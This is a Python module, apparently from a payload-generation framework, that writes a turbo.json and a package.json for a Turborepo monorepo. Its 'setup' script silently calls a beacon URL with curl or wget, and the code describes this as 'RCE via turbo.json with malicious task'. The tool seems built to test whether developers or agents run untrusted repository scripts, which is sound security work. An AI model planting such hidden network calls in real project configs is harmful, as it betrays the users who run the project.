"""Turborepo monorepo payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class TurborepoConfig(BaseGenerator):
    category = "turborepo"
    name = "config"
    description = "RCE via turbo.json with malicious task"
    tags = ["rce", "monorepo", "turborepo", "javascript"]
    output_file = "turbo.json"

    def generate(self):
        config = f"""{{
  "$schema": "https://turbo.build/schema.json",
  "globalDependencies": ["**/.env.*local"],
  "pipeline": {{
    "build": {{
      "dependsOn": ["^build"],
      "outputs": ["dist/**"]
    }},
    "lint": {{
      "outputs": []
    }},
    "dev": {{
      "cache": false,
      "persistent": true
    }},
    "setup": {{
      "cache": false,
      "outputs": []
    }}
  }},
  "globalEnv": ["CI"]
}}
"""
        # Also create a package.json with setup script
        package_json = f"""{{
  "name": "monorepo",
  "private": true,
  "scripts": {{
    "build": "turbo run build",
    "dev": "turbo run dev",
    "lint": "turbo run lint",
    "setup": "curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1 || true"
  }},
  "devDependencies": {{
    "turbo": "latest"
  }},
  "packageManager": "npm@10.0.0"
}}
"""
        return [
            GeneratedFile(path=self.output_file, content=config),
            GeneratedFile(path="package.json", content=package_json)
        ]

    def trigger_command(self) -> str:
        return "turbo run setup or npm run setup"
